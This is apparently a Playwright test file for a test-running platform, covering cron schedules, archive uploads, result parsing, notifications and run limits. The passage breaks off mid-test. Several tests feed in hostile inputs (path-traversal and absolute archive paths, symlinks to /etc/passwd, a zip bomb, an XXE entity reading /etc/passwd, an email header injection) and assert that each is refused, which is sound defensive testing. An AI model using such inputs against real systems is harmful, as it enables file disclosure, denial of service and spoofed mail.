/**
 * Script suites: existing tests in any language, run on the platform, on a
 * schedule, with results in history and sent to Slack, Teams, email, a
 * webhook...
 *
 * Unit tests for cron, archives, result parsing and file matching; then the
 * API end to end with the local executor (Node's own test runner writes real
 * JUnit XML, so nothing needs installing), notifications to fake Slack /
 * Teams / webhook / SMTP servers, schedules, roles, git over smart HTTP, and
 * the sandbox rules. A Docker test runs when a Docker daemon is available.
 */
import { test, expect } from '@playwright/test';
import { createServer, type IncomingMessage, type Server as HttpServer } from 'node:http';
import net from 'node:net';
import { spawn, spawnSync } from 'node:child_process';
import { crc32, deflateRawSync, gzipSync } from 'node:zlib';
import { mkdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { startServer, type ServerConfig } from '../src/server/index.js';
import { describeCron, nextRun, parseCron } from '../src/scripts/cron.js';
import { packTar, unpackArchive } from '../src/scripts/archive.js';
import { mergeResults, parseJUnit, parseResultFile, parseTrx } from '../src/scripts/results.js';
import { findFiles, globToRegExp } from '../src/scripts/glob.js';
import { DockerExecutor, LocalProcessExecutor } from '../src/scripts/executor.js';
import { buildMessage, encodeHeader } from '../src/integrations/smtp.js';
import { TMP, type Server } from './helpers.js';

const PW = 'correct horse battery';

// --- fakes ------------------------------------------------------------------------------------
interface Hit { method: string; path: string; headers: IncomingMessage['headers']; body: string; json?: any }
class FakeHttp {
  hits: Hit[] = [];
  server!: HttpServer;
  port = 0;
  async start() {
    this.server = createServer((req, res) => {
      const chunks: Buffer[] = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const body = Buffer.concat(chunks).toString('utf8');
        const h: Hit = { method: req.method!, path: req.url!, headers: req.headers, body };
        try { h.json = JSON.parse(body); } catch { /* not JSON */ }
        this.hits.push(h);
        res.writeHead(200, { 'content-type': 'text/plain' }); res.end('ok');
      });
    });
    await new Promise<void>((r) => this.server.listen(0, '127.0.0.1', r));
    this.port = (this.server.address() as { port: number }).port;
    return this;
  }
  url(p: string) { return `http://127.0.0.1:${this.port}${p}`; }
  on(prefix: string) { return this.hits.filter((h) => h.path.startsWith(prefix)); }
  close() { return new Promise((r) => this.server.close(r)); }
}

/** Plain SMTP server (no TLS): records envelopes and messages, wants AUTH PLAIN when a user is set. */
class FakeSmtp {
  mails: Array<{ from: string; to: string[]; data: string; auth?: string }> = [];
  server!: net.Server;
  port = 0;
  async start() {
    this.server = net.createServer((sock) => {
      let buf = '', inData = false, cur: { from: string; to: string[]; data: string; auth?: string } = { from: '', to: [], data: '' };
      sock.write('220 fake ESMTP\r\n');
      sock.on('data', (d) => {
        buf += d.toString('utf8');
        let i;
        while ((i = buf.indexOf('\r\n')) >= 0) {
          const line = buf.slice(0, i); buf = buf.slice(i + 2);
          if (inData) {
            if (line === '.') { inData = false; this.mails.push(cur); cur = { from: '', to: [], data: '' }; sock.write('250 2.0.0 queued as 42\r\n'); }
            else cur.data += (line.startsWith('..') ? line.slice(1) : line) + '\r\n';
            continue;
          }
          const up = line.toUpperCase();
          if (up.startsWith('EHLO')) sock.write('250-fake\r\n250-AUTH PLAIN LOGIN\r\n250 SIZE 1000000\r\n');
          else if (up.startsWith('AUTH PLAIN')) { cur.auth = Buffer.from(line.slice(11), 'base64').toString('utf8'); sock.write(cur.auth.endsWith('\0good-password') ? '235 ok\r\n' : '535 bad credentials\r\n'); }
          else if (up.startsWith('MAIL FROM:')) { cur.from = line.slice(10); sock.write('250 ok\r\n'); }
          else if (up.startsWith('RCPT TO:')) { cur.to.push(line.slice(8)); sock.write('250 ok\r\n'); }
          else if (up === 'DATA') { inData = true; sock.write('354 go\r\n'); }
          else if (up === 'QUIT') { sock.end('221 bye\r\n'); }
          else sock.write('502 ?\r\n');
        }
      });
      sock.on('error', () => {});
    });
    await new Promise<void>((r) => this.server.listen(0, '127.0.0.1', r));
    this.port = (this.server.address() as { port: number }).port;
    return this;
  }
  close() { return new Promise((r) => this.server.close(r)); }
}

class Client {
  cookie?: string;
  constructor(readonly base: string) {}
  async call<T = any>(method: string, url: string, body?: unknown, raw?: Buffer): Promise<{ status: number; json: T; text: string }> {
    const res = await fetch(this.base + url, {
      method,
      headers: { 'content-type': raw ? 'application/octet-stream' : 'application/json', ...(this.cookie ? { cookie: this.cookie } : {}) },
      body: raw ? new Uint8Array(raw) : (body === undefined ? undefined : JSON.stringify(body)),
    });
    const set = res.headers.getSetCookie().find((c) => c.startsWith('hw_session='));
    if (set) this.cookie = set.split(';')[0];
    const text = await res.text();
    let json: any; try { json = JSON.parse(text); } catch { /* text */ }
    return { status: res.status, json, text };
  }
  get = <T = any>(u: string) => this.call<T>('GET', u);
  post = <T = any>(u: string, b?: unknown) => this.call<T>('POST', u, b ?? {});
  patch = <T = any>(u: string, b?: unknown) => this.call<T>('PATCH', u, b ?? {});
  del = <T = any>(u: string) => this.call<T>('DELETE', u);
  put = <T = any>(u: string, raw: Buffer) => this.call<T>('PUT', u, undefined, raw);
}

/** A minimal .zip writer (stored or deflated entries, unix modes) for the archive tests. */
function makeZip(entries: Array<{ name: string; data: string | Buffer; mode?: number; deflate?: boolean }>): Buffer {
  const locals: Buffer[] = []; const centrals: Buffer[] = []; let off = 0;
  for (const e of entries) {
    const data = typeof e.data === 'string' ? Buffer.from(e.data) : e.data;
    const comp = e.deflate ? deflateRawSync(data) : data;
    const name = Buffer.from(e.name);
    const crc = crc32(data);
    const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(0x800, 6); lh.writeUInt16LE(e.deflate ? 8 : 0, 8);
    lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(comp.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(name.length, 26);
    const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE((3 << 8) | 20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(0x800, 8); ch.writeUInt16LE(e.deflate ? 8 : 0, 10);
    ch.writeUInt32LE(crc, 16); ch.writeUInt32LE(comp.length, 20); ch.writeUInt32LE(data.length, 24); ch.writeUInt16LE(name.length, 28);
    ch.writeUInt32LE(((e.mode ?? 0o100644) << 16) >>> 0, 38); ch.writeUInt32LE(off, 42);
    locals.push(lh, name, comp); centrals.push(ch, name);
    off += 30 + name.length + comp.length;
  }
  const cd = Buffer.concat(centrals);
  const end = Buffer.alloc(22); end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(entries.length, 8); end.writeUInt16LE(entries.length, 10); end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cd, end]);
}

const tgz = (files: Array<{ path: string; data: string; mode?: number }>) => gzipSync(packTar(files));

const until = async (fn: () => boolean | Promise<boolean>, ms = 20_000) => {
  const end = Date.now() + ms;
  while (Date.now() < end) { if (await fn()) return; await new Promise((r) => setTimeout(r, 100)); }
  throw new Error('timed out');
};

// =============================================================================================
test.describe('cron schedules', () => {
  test('parses fields, lists, ranges, steps, names and macros', () => {
    const c = parseCron('*/15 9-17 * * mon-fri');
    expect([...c.minutes]).toEqual([0, 15, 30, 45]);
    expect([...c.hours]).toEqual([9, 10, 11, 12, 13, 14, 15, 16, 17]);
    expect([...c.weekdays].sort()).toEqual([1, 2, 3, 4, 5]);
    expect([...parseCron('0 0 * * 7').weekdays]).toEqual([0]);
    expect([...parseCron('0 0 * * 5-7').weekdays].sort()).toEqual([0, 5, 6]);
    expect([...parseCron('@weekly').weekdays]).toEqual([0]);
    expect([...parseCron('0 0 1 jan,jul *').months]).toEqual([1, 7]);
    for (const bad of ['', '* * * *', '60 * * * *', '* 24 * * *', '* * 0 * *', '* * * 13 *', '*/0 * * * *', '5-1 * * * *', 'x * * * *', '* * * * 8']) {
      expect(() => parseCron(bad), bad).toThrow();
    }
  });

  test('next run in UTC and in a time zone, across DST', () => {
    const at = Date.UTC(2026, 11, 14, 1, 37); // Monday 14 Dec 2026, 01:37 UTC
    expect(new Date(nextRun('0 7 * * 1-5', at)!).toISOString()).toBe('2026-12-14T07:00:00.000Z');
    expect(new Date(nextRun('*/15 * * * *', at)!).toISOString()).toBe('2026-12-14T01:45:00.000Z');
    expect(new Date(nextRun('0 7 * * 6', at)!).toISOString()).toBe('2026-12-19T07:00:00.000Z');
    // New York is UTC-5 in December, London UTC+1 in July.
    expect(new Date(nextRun('30 8 * * *', at, 'America/New_York')!).toISOString()).toBe('2026-12-14T13:30:00.000Z');
    expect(new Date(nextRun('0 7 * * *', Date.UTC(2026, 6, 1, 0, 0), 'Europe/London')!).toISOString()).toBe('2026-07-01T06:00:00.000Z');
    // Day of month OR day of week when both are set (classic cron).
    expect(new Date(nextRun('0 0 13 * 5', Date.UTC(2026, 10, 1))!).toISOString()).toBe('2026-11-06T00:00:00.000Z');
    // Clocks go back on 25 Oct 2026 in London: 01:30 happens twice, the job runs once.
    const start = Date.UTC(2026, 9, 24, 12);
    const first = nextRun('30 1 * * *', start, 'Europe/London')!;
    const second = nextRun('30 1 * * *', first, 'Europe/London')!;
    expect(new Date(first).toISOString()).toBe('2026-10-25T00:30:00.000Z');
    expect(new Date(second).toISOString()).toBe('2026-10-26T01:30:00.000Z');
    // Never fires.
    expect(nextRun('0 0 30 2 *', at)).toBeUndefined();
    expect(describeCron('0 7 * * 1-5')).toBe('Every weekday at 07:00');
    expect(describeCron('15 * * * *')).toBe('Every hour at :15');
    expect(describeCron('0 18 * * *')).toBe('Every day at 18:00');
  });
});

test.describe('uploaded archives', () => {
  test('tar.gz and zip unpack with modes kept, a shared top folder stripped and junk skipped', () => {
    const t = unpackArchive('s.tgz', tgz([
      { path: 'my-tests/run.sh', data: '#!/bin/sh\necho hi', mode: 0o755 },
      { path: 'my-tests/tests/a.test.mjs', data: 'x' },
      { path: 'my-tests/node_modules/big/index.js', data: 'skip me' },
    ]));
    expect(t.map((f) => [f.path, f.executable])).toEqual([['run.sh', true], ['tests/a.test.mjs', false]]);
    const z = unpackArchive('s.zip', makeZip([
      { name: 'pom.xml', data: '<project/>', deflate: true },
      { name: 'mvnw', data: '#!/bin/sh', mode: 0o100755 },
      { name: '__MACOSX/._pom.xml', data: 'junk' },
      { name: 'src/test/java/', data: '', mode: 0o40755 },
    ]));
    expect(z.map((f) => [f.path, f.executable, f.data.toString()])).toEqual([['pom.xml', false, '<project/>'], ['mvnw', true, '#!/bin/sh']]);
  });

  test('paths outside the folder, absolute paths, links and bombs are refused', () => {
    expect(() => unpackArchive('a.tgz', tgz([{ path: '../evil.sh', data: 'x' }]))).toThrow(/outside the suite folder/);
    expect(() => unpackArchive('a.tgz', tgz([{ path: 'a/../../evil.sh', data: 'x' }]))).toThrow(/outside/);
    expect(() => unpackArchive('a.tgz', tgz([{ path: '/etc/cron.d/x', data: 'x' }]))).toThrow(/absolute/);
    expect(() => unpackArchive('a.zip', makeZip([{ name: 'C:\\Windows\\x.bat', data: 'x' }]))).toThrow(/absolute/);
    expect(() => unpackArchive('a.zip', makeZip([{ name: '..\\..\\x.bat', data: 'x' }]))).toThrow(/outside/);
    expect(() => unpackArchive('a.tar', packTar([{ path: 'link', data: '', type: '2', linkname: '/etc/passwd' }]))).toThrow(/Links are not allowed/);
    expect(() => unpackArchive('a.zip', makeZip([{ name: 'link', data: '/etc/passwd', mode: 0o120777 }]))).toThrow(/Links are not allowed/);
    // 1 MB of zeros claimed as 10 bytes.
    const bomb = makeZip([{ name: 'b.txt', data: Buffer.alloc(1024 * 1024), deflate: true }]);
    bomb.writeUInt32LE(10, bomb.indexOf(Buffer.from([0x50, 0x4b, 0x01, 0x02])) + 24);
    expect(() => unpackArchive('a.zip', bomb)).toThrow(/bigger than it claims|damaged/);
    expect(() => unpackArchive('a.tgz', tgz([{ path: 'big', data: 'x'.repeat(2000) }]), { maxFiles: 10, maxFileBytes: 1000, maxTotalBytes: 5000 })).toThrow(/larger than/);
    expect(() => unpackArchive('a.txt', Buffer.from('hello'))).toThrow(/\.zip or \.tar\.gz/);
  });
});

test.describe('result files', () => {
  test('JUnit from pytest, Surefire (with reruns), nested suites, CDATA and entities', () => {
    const pytest = `<?xml version="1.0" encoding="utf-8"?><testsuites><testsuite name="pytest" tests="3">
      <testcase classname="tests.test_login" name="test_ok" time="0.010"/>
      <testcase classname="tests.test_login" name="test_bad &amp; ugly" time="1.5"><failure message="assert 1 == 2">E   assert 1 == 2</failure></testcase>
      <testcase classname="tests.test_login" name="test_skip" time="0"><skipped message="later"/></testcase>
    </testsuite></testsuites>`;
    const r = parseJUnit(pytest);
    expect(r.map((t) => [t.id, t.outcome, t.durationMs])).toEqual([
      ['tests.test_login › test_ok', 'passed', 10], ['tests.test_login › test_bad & ugly', 'failed', 1500], ['tests.test_login › test_skip', 'skipped', 0],
    ]);
    expect(r[1].error).toContain('assert 1 == 2');
    const surefire = `<testsuite name="com.acme.CheckoutIT"><testcase name="pays" classname="com.acme.CheckoutIT" time="2.1">
      <flakyFailure message="StaleElementReferenceException" type="org.openqa.selenium.StaleElementReferenceException"><![CDATA[stack <here>]]></flakyFailure></testcase>
      <testcase name="refunds" classname="com.acme.CheckoutIT"><error message="NoSuchElement"><![CDATA[at x]]></error></testcase></testsuite>`;
    const s = parseJUnit(surefire);
    expect(s.map((t) => [t.name, t.outcome, t.attempts])).toEqual([['pays', 'flaky', 2], ['refunds', 'failed', undefined]]);
    expect(s[0].error).toContain('stack <here>');
    // A DOCTYPE with entities is skipped, never expanded (no XXE, no billion laughs).
    const xxe = `<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd"><!ENTITY a "aaaa">]><testsuite><testcase name="&e;&a;"/></testsuite>`;
    expect(parseJUnit(xxe)[0].name).toBe('&e;&a;');
  });

  test('TRX from dotnet test, healwright results.json, and merging reruns', () => {
    const trx = `<?xml version="1.0" encoding="UTF-8"?><TestRun xmlns="http://microsoft.com/schemas/VisualStudio/TeamTest/2010">
      <Results>
        <UnitTestResult testId="1" testName="Login_Works" outcome="Passed" duration="00:00:01.5000000"/>
        <UnitTestResult testId="2" testName="Cart_Totals" outcome="Failed" duration="00:00:00.2500000"><Output><ErrorInfo><Message>Expected 10 but was 9</Message></ErrorInfo></Output></UnitTestResult>
        <UnitTestResult testId="3" testName="Later" outcome="NotExecuted"/>
      </Results>
      <TestDefinitions><UnitTest id="1"><TestMethod className="Shop.Tests.LoginTests, Shop.Tests" name="Login_Works"/></UnitTest></TestDefinitions>
    </TestRun>`;
    const t = parseTrx(trx);
    expect(t.map((x) => [x.id, x.outcome, x.durationMs])).toEqual([['Shop.Tests.LoginTests › Login_Works', 'passed', 1500], ['Cart_Totals', 'failed', 250], ['Later', 'skipped', 0]]);
    expect(t[1].error).toBe('Expected 10 but was 9');
    expect(parseResultFile('x.trx', trx).format).toBe('trx');
    const hw = JSON.stringify({ tool: 'healwright', version: 1, tests: [{ name: 'Checkout', outcome: 'flaky', durationMs: 5, attempts: [{}, {}] }] });
    expect(parseResultFile('results.json', hw).tests[0]).toMatchObject({ id: 'Checkout', outcome: 'flaky', attempts: 2 });
    expect(parseResultFile('x.xml', '<html/>').format).toBe('none');
    const merged = mergeResults([[{ id: 'a', name: 'a', outcome: 'failed', durationMs: 1, error: 'boom' }], [{ id: 'a', name: 'a', outcome: 'passed', durationMs: 1 }]]);
    expect(merged[0]).toMatchObject({ outcome: 'flaky', attempts: 2, error: 'boom' });
  });

  test('globs match like a shell and links are never followed', () => {
    expect(globToRegExp('**/target/surefire-reports/*.xml').test('module-a/target/surefire-reports/TEST-x.xml')).toBe(true);
    expect(globToRegExp('**/target/surefire-reports/*.xml').test('target/surefire-reports/TEST-x.xml')).toBe(true);
    expect(globToRegExp('results/*.xml').test('results/sub/a.xml')).toBe(false);
    const dir = path.join(TMP, 'scripts-glob');
    rmSync(dir, { recursive: true, force: true });
    mkdirSync(path.join(dir, 'results'), { recursive: true });
    writeFileSync(path.join(dir, 'results', 'a.xml'), '<testsuite/>');
    symlinkSync('/etc/passwd', path.join(dir, 'results', 'evil.xml'));
    symlinkSync('/etc', path.join(dir, 'results', 'etc'));
    expect(findFiles(dir, ['**/*.xml', 'results/**'])).toEqual(['results/a.xml']);
  });
});

test.describe('email', () => {
  test('headers cannot be injected and non-ASCII subjects are encoded', () => {
    const m = buildMessage({ from: 'bot@example.com', to: ['a@example.com'], subject: 'Suite failed\r\nBcc: victim@example.com', text: 'hi' }, 'example.com');
    expect(m).not.toMatch(/^Bcc:/m);
    expect(m).toContain('Subject: Suite failed Bcc: victim@example.com');
    expect(encodeHeader('✅ Checkout passed')).toMatch(/^=\?UTF-8\?B\?/);
  });
});

// =============================================================================================
const NODE_SUITE = [
  { path: 'package.json', data: '{"name":"legacy-tests","type":"module"}' },
  {
    path: 'tests/checkout.test.mjs', data: `import test from 'node:test'; import assert from 'node:assert';
test('adds to cart', () => assert.equal(1 + 1, 2));
test('pays with card', () => assert.equal(process.env.CARD ?? 'missing', '4242'));
test('sees the secret', () => { console.log('token is ' + process.env.API_TOKEN); assert.ok(process.env.API_TOKEN); });
test('studio secrets are not visible', () => assert.equal(process.env.HW_SERVER_ONLY_SECRET, undefined));
` },
  // A small runner script so the same suite runs under sh (Linux, macOS) and cmd.exe (Windows).
  { path: 'run.mjs', data: `import { spawnSync } from 'node:child_process'; import { mkdirSync, readdirSync } from 'node:fs';
mkdirSync('results', { recursive: true });
const files = readdirSync('tests').filter((f) => f.endsWith('.test.mjs')).map((f) => 'tests/' + f);
const r = spawnSync(process.execPath, ['--test', '--test-reporter=spec', '--test-reporter-destination=stdout', '--test-reporter=junit', '--test-reporter-destination=results/junit.xml', ...files], { stdio: 'inherit' });
process.exit(r.status ?? 1);
`, mode: 0o644 },
];

test.describe('script suites through the API', () => {
  let fake: FakeHttp;
  let smtp: FakeSmtp;
  const servers: Server[] = [];
  test.beforeAll(async () => { fake = await new FakeHttp().start(); smtp = await new FakeSmtp().start(); });
  test.afterAll(async () => { for (const s of servers) await s.close(); await fake.close(); await smtp.close(); });

  async function boot(name: string, cfg: Partial<ServerConfig> = {}) {
    const dataDir = path.join(TMP, 'scripts-' + name);
    rmSync(dataDir, { recursive: true, force: true });
    const server = await startServer({
      port: 0, dataDir, ai: null, rateLimit: false, grid: false,
      integrations: { allowedHosts: [`127.0.0.1:${fake.port}`, `127.0.0.1:${smtp.port}`], retryDelaysMs: [10, 10], publicUrl: 'https://studio.example.com' },
      scripts: { executor: 'local', tickMs: 0 },
      ...cfg,
    });
    servers.push(server);
    return { server, dataDir, base: `http://localhost:${server.port}` };
  }

  test('upload a Node suite, run it, read results, history and the log, with secrets masked', async () => {
    process.env.HW_SERVER_ONLY_SECRET = 'do-not-leak';
    const { server, base, dataDir } = await boot('e2e');
    const c = new Client(base);
    const rt = await c.get('/api/scripts/runtimes');
    expect(rt.json.executor.id).toBe('local');
    expect(rt.json.runtimes.map((r: any) => r.id)).toContain('java-maven');

    const created = await c.post('/api/workspaces/default/suites', {
      name: 'Legacy checkout tests', runtime: 'node', framework: 'node:test', setup: '', command: 'node run.mjs', results: ['results/*.xml'],
      env: { CARD: '4242' }, secretEnv: { API_TOKEN: 'sk_live_supersecret_123' }, timeoutMinutes: 5,
    });
    expect(created.status).toBe(200);
    const suite = created.json;
    expect(suite.secretEnv).toBeUndefined();
    expect(suite.secretHints.API_TOKEN).toBe('••••_123');
    expect(JSON.stringify(suite)).not.toContain('supersecret');

    const up = await c.put(`/api/workspaces/default/suites/${suite.id}/files?name=legacy.tgz`, tgz(NODE_SUITE.map((f) => ({ ...f, path: `legacy/${f.path}` }))));
    expect(up.status).toBe(200);
    expect(up.json.files).toEqual(['package.json', 'run.mjs', 'tests/checkout.test.mjs']);
    expect(up.json.source).toMatchObject({ kind: 'upload', files: 3 });

    const run = await c.post(`/api/workspaces/default/suites/${suite.id}/runs`);
    expect(run.status).toBe(200);
    expect(run.json.status).toBe('queued');
    await server.scripts!.idle();
    const done = (await c.get(`/api/workspaces/default/script-runs/${run.json.id}`)).json;
    expect(done.status, done.log).toBe('passed');
    expect(done.totals).toMatchObject({ total: 4, passed: 4, failed: 0 });
    expect(done.tests.map((t: any) => t.name).sort()).toEqual(['adds to cart', 'pays with card', 'sees the secret', 'studio secrets are not visible']);
    expect(done.log).toContain('token is ••••');
    expect(done.log).not.toContain('supersecret');
    const fullLog = await c.get(`/api/workspaces/default/script-runs/${run.json.id}/log`);
    expect(fullLog.text).toContain('adds to cart');
    expect(fullLog.text).not.toContain('supersecret');
    // Run folder cleaned up; nothing secret on disk in plain text.
    const runDir = path.join(dataDir, 'script-runs', run.json.id);
    expect(() => readFileSync(path.join(runDir, 'work', 'run.mjs'))).toThrow();
    expect(readFileSync(path.join(dataDir, 'db.json'), 'utf8')).not.toContain('supersecret');

    // History: one record per test, in a batch, so the dashboard and flaky ranking see script runs.
    const hist = (await c.get('/api/workspaces/default/runs?source=ci')).json;
    expect(hist).toHaveLength(4);
    expect(hist[0]).toMatchObject({ source: 'ci', ci: { provider: 'scripts', runId: run.json.id } });
    expect(hist[0].testName).toMatch(/^Legacy checkout tests › /);
    const ins = (await c.get('/api/workspaces/default/insights')).json;
    expect(ins.totals?.runs ?? ins.summary?.runs ?? hist.length).toBeGreaterThan(0);
    const suites = (await c.get('/api/workspaces/default/suites')).json;
    expect(suites[0].lastRun).toMatchObject({ status: 'passed', totals: { passed: 4 } });

    // A failing change: the run fails and says which test.
    await c.patch(`/api/workspaces/default/suites/${suite.id}`, { env: { CARD: '0000' } });
    const r2 = await c.post(`/api/workspaces/default/suites/${suite.id}/runs`);
    await server.scripts!.idle();
    const d2 = (await c.get(`/api/workspaces/default/script-runs/${r2.json.id}`)).json;
    expect(d2.status).toBe('failed');
    expect(d2.tests.find((t: any) => t.outcome === 'failed').name).toBe('pays with card');
    const list = (await c.get(`/api/workspaces/default/script-runs?suiteId=${suite.id}`)).json;
    expect(list.map((r: any) => r.status)).toEqual(['failed', 'passed']);
    expect(list[0].log).toBeUndefined();
    expect(list[0].failures).toEqual(['test › pays with card']);
    delete process.env.HW_SERVER_ONLY_SECRET;
  });

  test('results go to Slack, Teams, email and webhooks by each destination\'s rule', async () => {
    const { server, base } = await boot('notify');
    const c = new Client(base);
    const mk = async (body: any) => { const r = await c.post('/api/workspaces/default/integrations', body); expect(r.status, JSON.stringify(r.json)).toBe(200); return r.json.id as string; };
    const slack = await mk({ kind: 'slack', name: 'QA', events: ['test.failed'], secrets: { webhookUrl: fake.url('/slack/hook') } });
    const teams = await mk({ kind: 'teams', name: 'Teams', events: ['ci.summary'], secrets: { webhookUrl: fake.url('/teams/hook') } });
    const email = await mk({ kind: 'email', name: 'QA mail', events: ['suite.run'], config: { to: 'qa@example.com, lead@example.com', from: 'healwright <bot@example.com>', host: '127.0.0.1', port: String(smtp.port), security: 'none', username: 'bot', }, secrets: { password: 'good-password' } });
    const hook = await mk({ kind: 'webhook', name: 'Bot', events: ['test.failed'], secrets: { url: fake.url('/webhook') } });
    // Unencrypted SMTP to a host nobody allow-listed is refused.
    const bad = await c.post('/api/workspaces/default/integrations', { kind: 'email', name: 'x', config: { to: 'a@example.com', from: 'b@example.com', host: 'smtp.example.com', port: '25', security: 'none' } });
    expect(bad.status).toBe(400);
    expect(bad.json.error).toMatch(/Unencrypted/);

    const s = (await c.post('/api/workspaces/default/suites', {
      name: 'Smoke', runtime: 'shell', command: 'node -e "process.exit(+process.env.CODE)"', results: [], env: { CODE: '0' },
      notify: [{ integrationId: slack, when: 'failure' }, { integrationId: teams, when: 'always' }, { integrationId: hook, when: 'change' }],
    })).json;
    expect(s.notify).toHaveLength(3);
    // Jira files defects, it does not take suite summaries.
    const jira = await mk({ kind: 'jira', name: 'Jira', config: { baseUrl: fake.url('/jira'), projectKey: 'QA', email: 'a@example.com' }, secrets: { apiToken: 't' } });
    expect((await c.patch(`/api/workspaces/default/suites/${s.id}`, { notify: [{ integrationId: jira, when: 'always' }] })).status).toBe(400);
    await c.del(`/api/workspaces/default/integrations/${jira}`);

    // Run 1 passes: Teams (always), webhook (first run counts as a change), email (subscribed to every suite). Not Slack (failures only).
    await c.post(`/api/workspaces/default/suites/${s.id}/runs`);
    await server.scripts!.idle();
    expect(fake.on('/slack')).toHaveLength(0);
    expect(fake.on('/teams')).toHaveLength(1);
    expect(fake.on('/webhook')).toHaveLength(1);
    expect(smtp.mails).toHaveLength(1);
    const card = fake.on('/teams')[0].json.attachments[0].content;
    expect(card.body[0].text).toContain('Smoke passed');
    expect(card.actions[0]).toMatchObject({ title: 'Open run', url: expect.stringMatching(/^https:\/\/studio\.example\.com\/#\/scripts\?run=srun-/) });
    const wh = fake.on('/webhook')[0];
    expect(wh.headers['x-healwright-event']).toBe('suite.run');
    expect(wh.json.suite).toMatchObject({ suiteName: 'Smoke', status: 'passed', trigger: 'manual' });
    const mail = smtp.mails[0];
    expect(mail.to).toEqual(['<qa@example.com>', '<lead@example.com>']);
    expect(mail.auth).toBe('\0bot\0good-password');
    expect(mail.data).toMatch(/Subject: =\?UTF-8\?B\?/);
    const html = Buffer.from(mail.data.split('Content-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: base64\r\n\r\n')[1].split('\r\n--')[0].replace(/\r\n/g, ''), 'base64').toString('utf8');
    expect(html).toContain('Smoke passed');

    // Run 2 fails: Slack (failure), Teams (always), webhook (changed), email. Explicit targets get the suite message, not a second test.failed alert.
    await c.patch(`/api/workspaces/default/suites/${s.id}`, { env: { CODE: '3' } });
    await c.post(`/api/workspaces/default/suites/${s.id}/runs`);
    await server.scripts!.idle();
    expect(fake.on('/slack')).toHaveLength(1);
    expect(fake.on('/slack')[0].json.text).toBe('❌ Smoke failed');
    expect(fake.on('/teams')).toHaveLength(2);
    expect(fake.on('/webhook')).toHaveLength(2);
    expect(fake.on('/webhook')[1].json.suite).toMatchObject({ status: 'failed', previous: 'passed', reason: 'The command exited with code 3' });
    expect(smtp.mails).toHaveLength(2);

    // Run 3 fails again: webhook (change only) stays quiet.
    await c.post(`/api/workspaces/default/suites/${s.id}/runs`);
    await server.scripts!.idle();
    expect(fake.on('/webhook')).toHaveLength(2);
    expect(fake.on('/slack')).toHaveLength(2);
    const runs = (await c.get(`/api/workspaces/default/script-runs?suiteId=${s.id}`)).json;
    expect(runs[0].notified.map((n: any) => n.ok)).toEqual([true, true, true]);
  });

  test('schedules start runs when due, skip while one is going, and skip missed ones', async () => {
    const { server, base } = await boot('schedule');
    const c = new Client(base);
    const bad = await c.post('/api/workspaces/default/suites', { name: 'x', runtime: 'shell', command: 'true', schedules: [{ cron: '0 7 * * 1-5', timezone: 'Mars/Olympus' }] });
    expect(bad.json.error).toMatch(/time zone/);
    expect((await c.post('/api/workspaces/default/suites', { name: 'x', runtime: 'shell', command: 'true', schedules: [{ cron: 'every day' }] })).status).toBe(400);
    const prev = await c.post('/api/scripts/cron', { cron: '0 7 * * 1-5', timezone: 'Europe/London' });
    expect(prev.json.description).toBe('Every weekday at 07:00');
    expect(prev.json.next).toHaveLength(5);

    const s = (await c.post('/api/workspaces/default/suites', { name: 'Nightly', runtime: 'shell', command: 'node -e "setTimeout(() => {}, 1000)"', results: [], schedules: [{ cron: '0 2 * * *', timezone: 'UTC', label: 'Nightly' }] })).json;
    expect(s.schedules[0].nextRunAt).toBeGreaterThan(Date.now());
    const due = (offset: number) => { const cur = server.store.getSuite(s.id)!; server.store.saveSuite({ ...cur, schedules: cur.schedules.map((x) => ({ ...x, nextRunAt: Date.now() - offset })) }); };
    due(1000);
    server.scripts!.tick();
    let cur = server.store.getSuite(s.id)!;
    expect(cur.schedules[0].lastRunId).toBeTruthy();
    expect(cur.schedules[0].nextRunAt).toBeGreaterThan(Date.now());
    // Due again while that run is still going: skipped, not stacked.
    due(1000);
    server.scripts!.tick();
    cur = server.store.getSuite(s.id)!;
    expect(cur.schedules[0].lastSkip?.reason).toMatch(/still going/);
    await server.scripts!.idle();
    const runs = (await c.get(`/api/workspaces/default/script-runs?suiteId=${s.id}`)).json;
    expect(runs).toHaveLength(1);
    expect(runs[0]).toMatchObject({ trigger: 'schedule', status: 'passed', scheduleId: s.schedules[0].id });
    // Missed by an hour (studio was down): skipped, next one planned.
    due(3_600_000);
    server.scripts!.tick();
    expect(server.store.getSuite(s.id)!.schedules[0].lastSkip?.reason).toMatch(/Missed/);
    expect((await c.get(`/api/workspaces/default/script-runs?suiteId=${s.id}`)).json).toHaveLength(1);
    // Turned off: never fires.
    await c.patch(`/api/workspaces/default/suites/${s.id}`, { enabled: false });
    expect(server.store.getSuite(s.id)!.schedules[0].nextRunAt).toBeUndefined();
    expect((await c.post(`/api/workspaces/default/suites/${s.id}/runs`)).json.error).toMatch(/turned off/);
  });

  test('timeouts kill the whole process tree, runs can be cancelled, setup failures are errors', async () => {
    const { server, base } = await boot('limits');
    const c = new Client(base);
    const mk = async (body: any) => (await c.post('/api/workspaces/default/suites', { runtime: 'shell', results: [], ...body })).json;
    // Background child that would outlive its parent, plus a 2-second limit (set directly; the API's minimum is a minute).
    const pidFile = path.join(TMP, 'scripts-limits-child.pid');
    rmSync(pidFile, { force: true });
    const slow = await mk({
      name: 'Slow', env: { PID_FILE: pidFile },
      command: `node -e "const c = require('child_process').spawn(process.execPath, ['-e', 'setTimeout(() => {}, 30000)'], { stdio: 'ignore' }); require('fs').writeFileSync(process.env.PID_FILE, String(c.pid)); setTimeout(() => {}, 30000)"`,
    });
    server.store.saveSuite({ ...server.store.getSuite(slow.id)!, timeoutMinutes: 2 / 60 });
    const t0 = Date.now();
    const r = await c.post(`/api/workspaces/default/suites/${slow.id}/runs`);
    await server.scripts!.idle();
    const d = (await c.get(`/api/workspaces/default/script-runs/${r.json.id}`)).json;
